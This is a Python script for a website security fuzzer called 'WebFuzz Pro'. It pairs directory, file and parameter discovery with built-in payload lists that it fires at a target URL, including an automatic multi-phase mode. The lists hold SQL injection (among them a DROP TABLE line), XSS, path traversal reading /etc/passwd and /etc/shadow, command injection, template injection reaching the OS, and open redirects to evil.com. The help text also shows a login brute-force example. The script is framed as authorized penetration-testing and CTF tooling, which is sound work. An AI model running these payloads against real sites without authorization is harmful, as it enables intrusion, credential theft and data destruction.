#!/usr/bin/env python3
"""
WebFuzz Pro - Full-Auto Website Security Fuzzing Tool
WARNING: For authorized penetration testing, CTF challenges, and security research only.
"""

import argparse
import sys
import os
import time
import json
import csv
import signal
import threading
import hashlib
import re
from dataclasses import dataclass, field, asdict
from typing import Optional, List, Dict, Set
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import quote, urljoin
import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# ─────────────────────────────────────────────────────────────────────────────
# BUILT-IN WORDLISTS
# ─────────────────────────────────────────────────────────────────────────────
WORDLISTS: Dict[str, List[str]] = {
    "dirs": [
        "admin","administrator","api","app","application","assets","auth","backup",
        "bin","blog","cache","cgi-bin","cmd","config","console","content","control",
        "css","data","dashboard","database","db","debug","dev","dist","docs",
        "download","downloads","error","errors","files","fonts","forum","home",
        "images","img","include","includes","index","internal","js","lib","login",
        "logout","logs","manage","media","misc","modules","new","old","panel","php",
        "phpmyadmin","portal","private","public","register","resources","scripts",
        "secret","secure","server-status","server-info","setup","shop","site","sql",
        "static","stats","store","system","temp","test","tests","tmp","tools",
        "upload","uploads","user","users","v1","v2","v3","vendor","web","webadmin",
        "wp-admin","wp-content","wp-includes","wp-login","xmlrpc.php",
        ".git",".svn",".env",".htaccess",".htpasswd","robots.txt","sitemap.xml",
        "crossdomain.xml","security.txt",".well-known","api-docs","swagger",
        "actuator","health","metrics","info","status","ping","version",
    ],
    "files": [
        "index.php","index.html","index.htm","index.asp","index.aspx","index.jsp",
        "config.php","config.yml","config.yaml","config.json","config.ini",
        "settings.php","settings.py","settings.yml","app.py","app.js","server.js",
        "main.py","main.js","login.php","admin.php","upload.php","shell.php",
        "info.php","phpinfo.php","test.php","debug.php","backup.sql","backup.zip",
        "backup.tar.gz","dump.sql","db.sql","database.sql","data.sql",
        ".env",".env.local",".env.prod",".env.development",".env.example",
        "Dockerfile","docker-compose.yml","package.json","package-lock.json",
        "composer.json","requirements.txt","Gemfile","web.config","wp-config.php",
        "wp-config.php.bak","wp-config.php.old","readme.md","README.md",
        "CHANGELOG.md","license.txt","robots.txt","sitemap.xml",
        "swagger.json","openapi.json","api-docs.json","openapi.yaml",
        "credentials.json","secrets.json","keys.json","tokens.json",
        ".bash_history",".ssh/id_rsa",".ssh/authorized_keys",
        "id_rsa","id_rsa.pub","private.key","server.key","certificate.crt",
        "error.log","access.log","debug.log","application.log",
    ],
    "params": [
        "id","page","file","path","url","redirect","next","return","to","from",
        "src","dest","destination","query","q","search","s","keyword","key",
        "token","auth","api_key","apikey","api-key","secret","password","passwd",
        "pwd","user","username","email","name","type","format","output","debug",
        "test","admin","action","cmd","command","exec","execute","run","shell",
        "data","input","payload","template","view","load","include","require",
        "read","write","upload","download","lang","language","locale","callback",
        "jsonp","ref","referrer","host","ip","port","proxy","target","uri","link",
        "href","img","image","cat","category","tag","sort","order","dir","folder",
        "year","month","day","date","time","start","end","limit","offset","count",
        "size","width","height","color","style","theme","layout","mode","step",
        "code","hash","signature","nonce","csrf","state","scope","grant_type",
    ],
    "extensions": [
        ".php",".asp",".aspx",".jsp",".py",".rb",".pl",".cgi",".html",".htm",
        ".json",".xml",".txt",".bak",".old",".orig",".backup",".copy",".1",
        ".sql",".db",".log",".conf",".config",".ini",".yaml",".yml",
        ".zip",".tar.gz",".tar",".gz",".7z",".rar",
    ],
    "sqli": [
        "'","''","`","``",",","\"","\"\"","/","//","\\","\\\\",
        "1'","1''","' OR '1'='1","' OR 1=1--","' OR 'x'='x",
        "1 OR 1=1","1' OR '1'='1'--","admin'--","admin'/*",
        "' UNION SELECT NULL--","' UNION SELECT NULL,NULL--",
        "1; DROP TABLE users--","1' AND SLEEP(5)--","1 AND 1=1",
        "1 AND 1=2","' AND '1'='1","' AND '1'='2",
        "1' ORDER BY 1--","1' ORDER BY 2--","1' ORDER BY 100--",
        "1 UNION ALL SELECT NULL--","admin' #","\" OR \"\"=\"",
        "' OR 1=1#","1; WAITFOR DELAY '0:0:5'--",
    ],
    "xss": [
        "<script>alert(1)</script>","<script>alert('XSS')</script>",
        "<img src=x onerror=alert(1)>","<img src=x onerror=alert('XSS')>",
        "javascript:alert(1)","<svg onload=alert(1)>","<svg/onload=alert(1)>",
        "'><script>alert(1)</script>","\"><script>alert(1)</script>",
        "<body onload=alert(1)>","{{7*7}}","${7*7}","#{7*7}","<%= 7*7 %>",
        "<script>alert(document.domain)</script>",
        "<script>alert(document.cookie)</script>",
        "<iframe src=javascript:alert(1)>",
        "<details open ontoggle=alert(1)>",
        "';alert(1)//","</script><script>alert(1)</script>",
        "<ScRiPt>alert(1)</sCrIpT>","<img src=\"x\" onerror=\"alert(1)\">",
    ],
    "lfi": [
        "../etc/passwd","../../etc/passwd","../../../etc/passwd",
        "../../../../etc/passwd","../../../../../etc/passwd",
        "../../../../../../etc/passwd","../../../../../../../etc/passwd",
        "/etc/passwd","/etc/shadow","/etc/hosts","/etc/hostname",
        "/proc/version","/proc/self/environ","/proc/self/cmdline",
        "/var/log/apache2/access.log","/var/log/nginx/access.log",
        "....//....//etc/passwd","..%2F..%2Fetc%2Fpasswd",
        "%2e%2e%2fetc%2fpasswd","..%252F..%252Fetc%252Fpasswd",
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd","..%c0%af..%c0%afetc%c0%afpasswd",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=convert.base64-encode/resource=../config.php",
        "php://input","expect://id","data://text/plain,<?php system('id');?>",
        "file:///etc/passwd","zip://shell.jpg%23shell.php",
    ],
    "rce": [
        ";id","| id","&& id","`id`","$(id)",
        ";ls","|ls","&& ls",";ls -la",
        ";whoami","|whoami","&& whoami",
        ";cat /etc/passwd","|cat /etc/passwd",
        ";sleep 5","|sleep 5","&& sleep 5","'; sleep 5; '",
        "1;id","1|id","1&&id","1`id`","1$(id)",
        "; ping -c 4 127.0.0.1","| ping -c 4 127.0.0.1",
        ";curl http://127.0.0.1/","|curl http://127.0.0.1/",
        "%0aid","%0a id","%0a%0aid","${IFS}id","$IFS$9id",
    ],
    "ssti": [
        "{{7*7}}","{{7*'7'}}","${7*7}","<%= 7*7 %>","#{7*7}",
        "{{config}}","{{self}}","{{request}}","{{''.__class__}}",
        "{{''.__class__.__mro__}}","{{''.__class__.__mro__[1].__subclasses__()}}",
        "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
        "{{7*7}}{{7*7}}","#{ 7 * 7 }","*{7*7}","{7*7}",
        "{{request.environ}}","{{self._TemplateReference__context.cycler.__init__.__globals__.os}}",
    ],
    "open_redirect": [
        "https://evil.com","//evil.com","/\\evil.com",r"\/evil.com",
        "http://evil.com","https:evil.com","//evil.com/%2F..",
        "javascript:alert(1)","data:text/html,<script>alert(1)</script>",
        "%2Fevil.com","..%2F..%2Fevil.com",
        "http%3A%2F%2Fevil.com","%68%74%74%70%3A%2F%2Fevil.com",
    ],
}

# ─────────────────────────────────────────────────────────────────────────────
# DATA CLASSES
# ─────────────────────────────────────────────────────────────────────────────
@dataclass
class FuzzResult:
    url: str
    method: str
    status: int
    length: int
    words: int
    lines: int
    time_ms: float
    payload: str
    redirect: str = ""
    interesting: bool = False
    note: str = ""
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class Config:
    url: str
    wordlist: Optional[str] = None
    wordlist_type: str = "dirs"
    method: str = "GET"
    threads: int = 50
    timeout: int = 10
    delay: float = 0.0
    rate: int = 0
    headers: Dict[str, str] = field(default_factory=dict)
    cookies: Dict[str, str] = field(default_factory=dict)
    data: str = ""
    proxy: str = ""
    follow_redirects: bool = False
    verify_ssl: bool = False
    filter_codes: List[int] = field(default_factory=list)
    match_codes: List[int] = field(default_factory=list)
    filter_size: List[int] = field(default_factory=list)
    filter_words: List[int] = field(default_factory=list)
    filter_lines: List[int] = field(default_factory=list)
    match_regex: str = ""
    recursive: bool = False
    recursive_depth: int = 2
    extensions: List[str] = field(default_factory=list)
    output_file: str = ""
    output_format: str = "json"
    verbose: bool = False
    auto_calibrate: bool = True
    auto_mode: bool = False


# ─────────────────────────────────────────────────────────────────────────────
# TERMINAL COLORS
# ─────────────────────────────────────────────────────────────────────────────
class C:
    R    = '\033[91m'
    G    = '\033[92m'
    Y    = '\033[93m'
    B    = '\033[94m'
    M    = '\033[95m'
    CY   = '\033[96m'
    W    = '\033[97m'
    BOLD = '\033[1m'
    DIM  = '\033[2m'
    RST  = '\033[0m'

    @classmethod
    def disable(cls):
        for attr in ['R','G','Y','B','M','CY','W','BOLD','DIM','RST']:
            setattr(cls, attr, '')


def _sc(code: int) -> str:
    if 200 <= code < 300: return C.G
    if 300 <= code < 400: return C.Y
    if code in (401, 403): return C.M
    if 400 <= code < 500: return C.CY
    if 500 <= code < 600: return C.R
    return C.W


def print_banner():
    print(f"""
{C.CY}{C.BOLD}
 ██╗    ██╗███████╗██████╗ ███████╗██╗   ██╗███████╗███████╗
 ██║    ██║██╔════╝██╔══██╗██╔════╝██║   ██║╚════██║╚════██║
 ██║ █╗ ██║█████╗  ██████╔╝█████╗  ██║   ██║    ██╔╝    ██╔╝
 ██║███╗██║██╔══╝  ██╔══██╗██╔══╝  ██║   ██║   ██╔╝    ██╔╝
 ╚███╔███╔╝███████╗██████╔╝██║     ╚██████╔╝   ██║    ██║
  ╚══╝╚══╝ ╚══════╝╚═════╝ ╚═╝      ╚═════╝    ╚═╝    ╚═╝
{C.RST}{C.Y}           Full-Auto Website Security Fuzzing Tool  v1.0{C.RST}
{C.DIM}           github.com/you/webfuzz  |  Authorized use only{C.RST}
""")


# ─────────────────────────────────────────────────────────────────────────────
# WORDLIST MANAGER
# ─────────────────────────────────────────────────────────────────────────────
class WordlistManager:
    def __init__(self, config: Config):
        self.config = config

    def load(self) -> List[str]:
        if self.config.wordlist:
            words = self._load_file(self.config.wordlist)
        else:
            words = list(WORDLISTS.get(self.config.wordlist_type, WORDLISTS["dirs"]))

        if self.config.extensions and self.config.wordlist_type in ("dirs", "files"):
            expanded: List[str] = []
            for w in words:
                expanded.append(w)
                if not any(w.endswith(ext) for ext in self.config.extensions):
                    for ext in self.config.extensions:
                        expanded.append(w + ext)
            return expanded

        return words

    @staticmethod
    def _load_file(path: str) -> List[str]:
        if not os.path.isfile(path):
            print(f"{C.R}[!] Wordlist not found: {path}{C.RST}")
            sys.exit(1)
        with open(path, errors='ignore') as f:
            return [ln.strip() for ln in f if ln.strip() and not ln.startswith('#')]


# ─────────────────────────────────────────────────────────────────────────────
# HTTP ENGINE
# ─────────────────────────────────────────────────────────────────────────────
class HTTPEngine:
    UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/120.0 Safari/537.36")

    def __init__(self, config: Config):
        self.config = config
        self.session = self._build_session()
        self._rate_lock = threading.Lock()
        self._last_req = 0.0

    def _build_session(self) -> requests.Session:
        s = requests.Session()
        s.headers.update({
            "User-Agent": self.UA,
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate",
            "Connection": "keep-alive",
        })
        s.headers.update(self.config.headers)
        s.cookies.update(self.config.cookies)
        if self.config.proxy:
            s.proxies = {"http": self.config.proxy, "https": self.config.proxy}
        return s

    def _throttle(self):
        if self.config.rate <= 0:
            return
        interval = 1.0 / self.config.rate
        with self._rate_lock:
            wait = interval - (time.monotonic() - self._last_req)
            if wait > 0:
                time.sleep(wait)
            self._last_req = time.monotonic()

    def request(self, url: str, method: str = "GET",
                data: str = "", payload: str = "") -> FuzzResult:
        self._throttle()
        if self.config.delay > 0:
            time.sleep(self.config.delay)

        start = time.monotonic()
        try:
            kwargs: dict = {
                "timeout": self.config.timeout,
                "verify": self.config.verify_ssl,
                "allow_redirects": self.config.follow_redirects,
            }
            if method in ("POST", "PUT", "PATCH"):
                kwargs["data"] = data or self.config.data

            resp = self.session.request(method, url, **kwargs)
            ms = (time.monotonic() - start) * 1000
            body = resp.text
            redirect_url = resp.url if resp.history else ""

            return FuzzResult(
                url=url, method=method,
                status=resp.status_code,
                length=len(resp.content),
                words=len(body.split()),
                lines=body.count('\n') + 1,
                time_ms=ms,
                payload=payload,
                redirect=redirect_url,
            )
        except requests.exceptions.Timeout:
            return FuzzResult(url=url, method=method, status=0, length=0,
                              words=0, lines=0,
                              time_ms=self.config.timeout * 1000,
                              payload=payload, note="TIMEOUT")
        except Exception as exc:
            return FuzzResult(url=url, method=method, status=0, length=0,
                              words=0, lines=0, time_ms=0,
                              payload=payload, note=f"ERR:{exc}")


# ─────────────────────────────────────────────────────────────────────────────
# RESPONSE FILTER
# ─────────────────────────────────────────────────────────────────────────────
class ResponseFilter:
    def __init__(self, config: Config):
        self.config = config
        self.baseline_sizes: Set[int] = set()
        self.baseline_words: Set[int] = set()
        self._regex = re.compile(config.match_regex) if config.match_regex else None

    def set_baseline(self, results: List[FuzzResult]):
        for r in results:
            if r.status != 0:
                self.baseline_sizes.add(r.length)
                self.baseline_words.add(r.words)

    def accepts(self, r: FuzzResult) -> bool:
        if r.status == 0:
            return False

        # Whitelist / blacklist by status
        if self.config.match_codes:
            if r.status not in self.config.match_codes:
                return False
        elif self.config.filter_codes:
            if r.status in self.config.filter_codes:
                return False
        else:
            if r.status == 404:
                return False

        # Size / word / line filters
        if r.length in self.config.filter_size:
            return False
        if r.words in self.config.filter_words:
            return False
        if r.lines in self.config.filter_lines:
            return False

        # Baseline calibration: wildcard 404s share the same body size
        if self.config.auto_calibrate and self.baseline_sizes:
            if r.length in self.baseline_sizes:
                return False

        # Regex match on full URL
        if self._regex and not self._regex.search(r.url):
            return False

        return True

    @staticmethod
    def annotate(r: FuzzResult):
        r.interesting = True
        notes = {
            200: "OK", 201: "Created", 204: "No Content",
            301: "Moved Permanently", 302: "Found", 307: "Temp Redirect",
            401: "Unauthorized", 403: "Forbidden", 405: "Method Not Allowed",
            429: "Rate Limited", 500: "Server Error", 502: "Bad Gateway",
        }
        r.note = notes.get(r.status, r.note or "")


# ─────────────────────────────────────────────────────────────────────────────
# BASELINE CALIBRATOR
# ─────────────────────────────────────────────────────────────────────────────
class Calibrator:
    _PROBES = [
        "calibrate_xyzzy_9f3k2",
        "nonexistent_abc123_fuzz",
        "zzz_notfound_3j9x7_test",
    ]

    def __init__(self, engine: HTTPEngine, base_url: str):
        self.engine = engine
        self.base_url = base_url

    def run(self) -> List[FuzzResult]:
        results = []
        for probe in self._PROBES:
            url = (self.base_url.replace("FUZZ", probe)
                   if "FUZZ" in self.base_url
                   else self.base_url.rstrip('/') + '/' + probe)
            r = self.engine.request(url, payload=probe)
            results.append(r)
        return results


# ─────────────────────────────────────────────────────────────────────────────
# REPORTER
# ─────────────────────────────────────────────────────────────────────────────
class Reporter:
    HEADER = (f"\n{'─'*90}\n"
              f"{'STATUS':>6}  {'SIZE':>9}  {'WORDS':>7}  {'LINES':>6}  "
              f"{'TIME':>8}  URL\n"
              f"{'─'*90}")

    def __init__(self, config: Config):
        self.config = config
        self.results: List[FuzzResult] = []
        self._total = 0
        self._lock = threading.Lock()

    def print_header(self):
        print(self.HEADER)

    def tick(self):
        with self._lock:
            self._total += 1

    def record(self, r: FuzzResult):
        with self._lock:
            self.results.append(r)
            col = _sc(r.status)
            redir = f" → {r.redirect}" if r.redirect and r.redirect != r.url else ""
            note  = f" [{r.note}]" if r.note else ""
            print(
                f"{col}[{r.status:>3}]{C.RST} "
                f"{r.length:>9}B  "
                f"{C.DIM}{r.words:>7}W  {r.lines:>6}L{C.RST}  "
                f"{r.time_ms:>7.1f}ms  "
                f"{C.B}{r.url}{C.RST}"
                f"{C.Y}{redir}{C.RST}"
                f"{C.M}{note}{C.RST}"
            )

    def print_summary(self, elapsed: float):
        found = sum(1 for r in self.results if r.interesting)
        print(f"\n{'─'*90}")
        print(f"{C.BOLD}Found:{C.RST} {C.G}{found}{C.RST} interesting  |  "
              f"Total requests: {len(self.results)}  |  "
              f"Elapsed: {elapsed:.2f}s  |  "
              f"Req/s: {len(self.results)/elapsed:.1f}")
        if self.config.output_file:
            self._save()

    def _save(self):
        path = self.config.output_file
        fmt  = self.config.output_format
        data = [r.to_dict() for r in self.results if r.interesting]
        if not data:
            print(f"{C.Y}[!] No interesting results to save.{C.RST}")
            return
        if fmt == "json":
            with open(path, 'w') as f:
                json.dump(data, f, indent=2)
        elif fmt == "csv":
            with open(path, 'w', newline='') as f:
                w = csv.DictWriter(f, fieldnames=data[0].keys())
                w.writeheader(); w.writerows(data)
        else:
            with open(path, 'w') as f:
                for r in data:
                    f.write(f"[{r['status']}] {r['url']}  size={r['length']}\n")
        print(f"{C.G}[+] Saved {len(data)} results → {path}{C.RST}")


# ─────────────────────────────────────────────────────────────────────────────
# CORE FUZZER
# ─────────────────────────────────────────────────────────────────────────────
class Fuzzer:
    def __init__(self, config: Config, reporter: Optional[Reporter] = None,
                 filt: Optional[ResponseFilter] = None):
        self.config   = config
        self.engine   = HTTPEngine(config)
        self.filt     = filt or ResponseFilter(config)
        self.reporter = reporter or Reporter(config)
        self.wm       = WordlistManager(config)
        self._stop    = threading.Event()
        self._dirs: List[str] = []

        signal.signal(signal.SIGINT, self._interrupt)

    def _interrupt(self, *_):
        print(f"\n{C.Y}[!] Interrupted — showing partial results…{C.RST}")
        self._stop.set()

    def _make_url(self, payload: str) -> str:
        encoded = quote(payload, safe='')
        if "FUZZ" in self.config.url:
            return self.config.url.replace("FUZZ", encoded)
        return self.config.url.rstrip('/') + '/' + encoded

    def _make_post_data(self, payload: str) -> str:
        if self.config.data and "FUZZ" in self.config.data:
            return self.config.data.replace("FUZZ", quote(payload, safe=''))
        return self.config.data

    def _calibrate(self):
        print(f"{C.CY}[*] Calibrating baseline…{C.RST}")
        cal = Calibrator(self.engine, self.config.url)
        baselines = cal.run()
        self.filt.set_baseline(baselines)
        sizes = {b.length for b in baselines if b.status != 0}
        if self.config.verbose:
            for b in baselines:
                print(f"    {C.DIM}baseline {b.status} size={b.length} words={b.words}{C.RST}")
        print(f"{C.CY}[*] Auto-filtering sizes: {sizes or '(none)'}{C.RST}")

    def _process(self, word: str) -> Optional[FuzzResult]:
        if self._stop.is_set():
            return None
        url  = self._make_url(word)
        data = self._make_post_data(word)
        r = self.engine.request(url, method=self.config.method,
                                data=data, payload=word)
        if self.filt.accepts(r):
            ResponseFilter.annotate(r)
            self.reporter.record(r)
            # Track for recursion (no extension = likely directory)
            if r.status in (200, 301, 302, 403) and '.' not in word:
                self._dirs.append(url)
        return r

    def run(self, words: Optional[List[str]] = None, depth: int = 0):
        words = words or self.wm.load()
        total = len(words)

        print(f"\n{C.G}[+] Target  : {C.BOLD}{self.config.url}{C.RST}")
        print(f"{C.CY}[*] Payloads: {total}  |  Threads: {self.config.threads}"
              f"  |  Method: {self.config.method}{C.RST}")

        if self.config.auto_calibrate:
            self._calibrate()

        self.reporter.print_header()
        t0 = time.monotonic()

        with ThreadPoolExecutor(max_workers=self.config.threads) as pool:
            futs = {pool.submit(self._process, w): w for w in words}
            done = 0
            for fut in as_completed(futs):
                if self._stop.is_set():
                    pool.shutdown(wait=False, cancel_futures=True)
                    break
                done += 1
                if done % 50 == 0 or done == total:
                    pct   = done / total * 100
                    found = sum(1 for r in self.reporter.results if r.interesting)
                    bar   = '█' * int(pct / 5) + '░' * (20 - int(pct / 5))
                    print(f"\r  {C.DIM}[{bar}] {pct:5.1f}%  {done}/{total}  "
                          f"found:{found}{C.RST}", end='', flush=True)

        print()
        self.reporter.print_summary(time.monotonic() - t0)

        if self.config.recursive and depth < self.config.recursive_depth:
            for dir_url in self._dirs:
                sub = Config(**{**vars(self.config),
                                'url': dir_url.rstrip('/') + '/FUZZ',
                                'recursive': True})
                print(f"\n{C.Y}[>] Recursing → {dir_url}{C.RST}")
                Fuzzer(sub, reporter=self.reporter,
                       filt=self.filt).run(depth=depth + 1)


# ─────────────────────────────────────────────────────────────────────────────
# FULL AUTO MODE
# ─────────────────────────────────────────────────────────────────────────────
class AutoFuzzer:
    """
    Runs a structured multi-phase fuzz campaign automatically:
      1. Directory discovery
      2. File / backup discovery
      3. GET parameter discovery
      4. Security probes (SQLi / XSS / LFI / SSTI / RCE)
    """

    PHASES = [
        ("Directory Discovery",  "dirs"),
        ("File Discovery",       "files"),
        ("Parameter Discovery",  "params"),
    ]

    SECURITY_PROBES = [
        ("SQLi",          "sqli",         [200, 500]),
        ("XSS",           "xss",          [200]),
        ("LFI",           "lfi",          [200]),
        ("SSTI",          "ssti",         [200]),
        ("Open Redirect", "open_redirect", [301, 302]),
    ]

    def __init__(self, config: Config):
        self.config   = config
        self.reporter = Reporter(config)

    def _phase_config(self, wl_type: str, url: str) -> Config:
        return Config(
            url=url,
            wordlist_type=wl_type,
            threads=self.config.threads,
            timeout=self.config.timeout,
            delay=self.config.delay,
            rate=self.config.rate,
            headers=self.config.headers,
            cookies=self.config.cookies,
            proxy=self.config.proxy,
            follow_redirects=self.config.follow_redirects,
            verify_ssl=self.config.verify_ssl,
            recursive=self.config.recursive,
            recursive_depth=self.config.recursive_depth,
            verbose=self.config.verbose,
            auto_calibrate=True,
        )

    def _sep(self, title: str):
        print(f"\n{C.CY}{'═'*70}{C.RST}")
        print(f"{C.BOLD}  ▶ {title}{C.RST}")
        print(f"{C.CY}{'═'*70}{C.RST}")

    def run(self):
        base = self.config.url.rstrip('/')
        print(f"\n{C.M}{C.BOLD}[AUTO] Full-auto campaign on: {base}{C.RST}\n")

        # ── Phases 1-3: content discovery ──────────────────────────────────
        for name, wl_type in self.PHASES:
            self._sep(name)
            cfg = self._phase_config(wl_type, f"{base}/FUZZ")
            Fuzzer(cfg, reporter=self.reporter).run()

        # ── Phase 4: security probes on ?param=FUZZ ─────────────────────
        self._sep("Security Probes")
        engine = HTTPEngine(self.config)

        for probe_name, wl_key, interesting_codes in self.SECURITY_PROBES:
            payloads = WORDLISTS[wl_key]
            print(f"\n  {C.Y}[{probe_name}]{C.RST} {len(payloads)} payloads…")
            hits = 0
            for p in payloads:
                url = f"{base}/?q={quote(p, safe='')}"
                r = engine.request(url, payload=p)
                if r.status in interesting_codes:
                    col = _sc(r.status)
                    print(f"    {col}[{r.status}]{C.RST} "
                          f"{C.DIM}{url[:80]}{C.RST}  "
                          f"{C.R}← potential {probe_name}{C.RST}")
                    hits += 1
            if hits == 0:
                print(f"    {C.DIM}No anomalies detected.{C.RST}")

        # ── Final tally ─────────────────────────────────────────────────
        self._sep("AUTO MODE COMPLETE")
        found = sum(1 for r in self.reporter.results if r.interesting)
        print(f"  {C.BOLD}Interesting endpoints: {C.G}{found}{C.RST}")
        print(f"  {C.BOLD}Total requests sent:   {len(self.reporter.results)}{C.RST}\n")

        if self.config.output_file:
            self.reporter._save()


# ─────────────────────────────────────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────────────────────────────────────
def parse_args() -> argparse.Namespace:
    ap = argparse.ArgumentParser(
        prog="webfuzz",
        description="WebFuzz Pro — Full-Auto Website Security Fuzzing Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
EXAMPLES
  # Quick directory scan (built-in wordlist):
  python webfuzz.py -u https://target.com/FUZZ

  # Full auto mode (all phases, no FUZZ keyword needed):
  python webfuzz.py -u https://target.com --auto

  # Custom wordlist with extension appending:
  python webfuzz.py -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.bak

  # POST login fuzzing (username brute):
  python webfuzz.py -u https://target.com/login -m POST -d "user=FUZZ&pass=secret"

  # LFI probe:
  python webfuzz.py -u "https://target.com/?file=FUZZ" --mode lfi --mc 200

  # Filter noise, 50 threads, save to file:
  python webfuzz.py -u https://target.com/FUZZ -t 50 --fc 404,400 -o results.json

  # Through Burp proxy:
  python webfuzz.py -u https://target.com/FUZZ -x http://127.0.0.1:8080

LEGAL
  Only fuzz systems you have explicit written authorisation to test.
""",
    )

    ap.add_argument("-u","--url",     required=True,
                    help="Target URL. Place FUZZ as the injection point.")
    ap.add_argument("-w","--wordlist",
                    help="Path to external wordlist file.")
    ap.add_argument("--mode",
                    choices=list(WORDLISTS.keys()), default="dirs",
                    help="Built-in wordlist (default: dirs)")
    ap.add_argument("-m","--method",  default="GET",
                    choices=["GET","POST","PUT","DELETE","HEAD","OPTIONS","PATCH"],
                    help="HTTP method (default: GET)")
    ap.add_argument("-t","--threads", type=int, default=50,
                    help="Concurrent threads (default: 50)")
    ap.add_argument("--timeout",      type=int, default=10,
                    help="Request timeout seconds (default: 10)")
    ap.add_argument("--delay",        type=float, default=0.0,
                    help="Per-request delay in seconds (default: 0)")
    ap.add_argument("--rate",         type=int, default=0,
                    help="Max requests/sec; 0 = unlimited")
    ap.add_argument("-H","--header",  action="append", default=[],
                    help="Extra header: 'Name: Value'  (repeatable)")
    ap.add_argument("-b","--cookie",
                    help="Cookie string: 'name=val; name2=val2'")
    ap.add_argument("-d","--data",
                    help="POST body (use FUZZ as injection point)")
    ap.add_argument("-x","--proxy",
                    help="HTTP proxy URL  e.g. http://127.0.0.1:8080")
    ap.add_argument("-L","--follow-redirects", action="store_true",
                    help="Follow HTTP redirects")
    ap.add_argument("-k","--insecure", action="store_true", default=True,
                    help="Skip TLS verification (default: True)")
    ap.add_argument("--fc",
                    help="Filter status codes (csv): 404,400")
    ap.add_argument("--mc",
                    help="Match status codes (csv): 200,301,403")
    ap.add_argument("--fs",
                    help="Filter response sizes in bytes (csv)")
    ap.add_argument("--fw",
                    help="Filter response word counts (csv)")
    ap.add_argument("--mr",
                    help="Only show URLs matching this regex")
    ap.add_argument("-r","--recursive", action="store_true",
                    help="Recursive directory fuzzing")
    ap.add_argument("--depth",        type=int, default=2,
                    help="Max recursion depth (default: 2)")
    ap.add_argument("-e","--extensions",
                    help="Append extensions to each word: .php,.bak,.html")
    ap.add_argument("-o","--output",
                    help="Save results to file")
    ap.add_argument("--format",
                    choices=["json","csv","txt"], default="json",
                    help="Output format (default: json)")
    ap.add_argument("-v","--verbose",  action="store_true",
                    help="Verbose output")
    ap.add_argument("--no-calibrate", action="store_true",
                    help="Skip baseline calibration")
    ap.add_argument("--auto",         action="store_true",
                    help="Full auto mode — runs all discovery + probe phases")
    ap.add_argument("--no-color",     action="store_true",
                    help="Disable ANSI colors")

    return ap.parse_args()


def _csv_ints(s: Optional[str]) -> List[int]:
    if not s:
        return []
    return [int(x.strip()) for x in s.split(',') if x.strip().lstrip('-').isdigit()]


def build_config(args: argparse.Namespace) -> Config:
    headers: Dict[str, str] = {}
    for h in args.header:
        if ':' in h:
            k, v = h.split(':', 1)
            headers[k.strip()] = v.strip()

    cookies: Dict[str, str] = {}
    if args.cookie:
        for pair in args.cookie.split(';'):
            if '=' in pair:
                k, v = pair.strip().split('=', 1)
                cookies[k.strip()] = v.strip()

    extensions: List[str] = []
    if args.extensions:
        extensions = [(e if e.startswith('.') else '.' + e)
                      for e in args.extensions.split(',') if e.strip()]

    return Config(
        url=args.url,
        wordlist=args.wordlist,
        wordlist_type=args.mode,
        method=args.method,
        threads=args.threads,
        timeout=args.timeout,
        delay=args.delay,
        rate=args.rate,
        headers=headers,
        cookies=cookies,
        data=args.data or "",
        proxy=args.proxy or "",
        follow_redirects=args.follow_redirects,
        verify_ssl=not args.insecure,
        filter_codes=_csv_ints(args.fc),
        match_codes=_csv_ints(args.mc),
        filter_size=_csv_ints(args.fs),
        filter_words=_csv_ints(args.fw),
        match_regex=args.mr or "",
        recursive=args.recursive,
        recursive_depth=args.depth,
        extensions=extensions,
        output_file=args.output or "",
        output_format=args.format,
        verbose=args.verbose,
        auto_calibrate=not args.no_calibrate,
        auto_mode=args.auto,
    )


# ─────────────────────────────────────────────────────────────────────────────
# ENTRY POINT
# ─────────────────────────────────────────────────────────────────────────────
def main():
    args = parse_args()

    if args.no_color or not sys.stdout.isatty():
        C.disable()

    print_banner()
    print(f"{C.R}{C.BOLD}[!] LEGAL NOTICE: Only test systems you have explicit permission to access.{C.RST}\n")

    config = build_config(args)

    if config.auto_mode:
        AutoFuzzer(config).run()
    else:
        if "FUZZ" not in config.url and not config.data:
            print(f"{C.Y}[!] No FUZZ keyword in URL — appending payloads as path segments.{C.RST}")
        Fuzzer(config).run()


if __name__ == "__main__":
    main()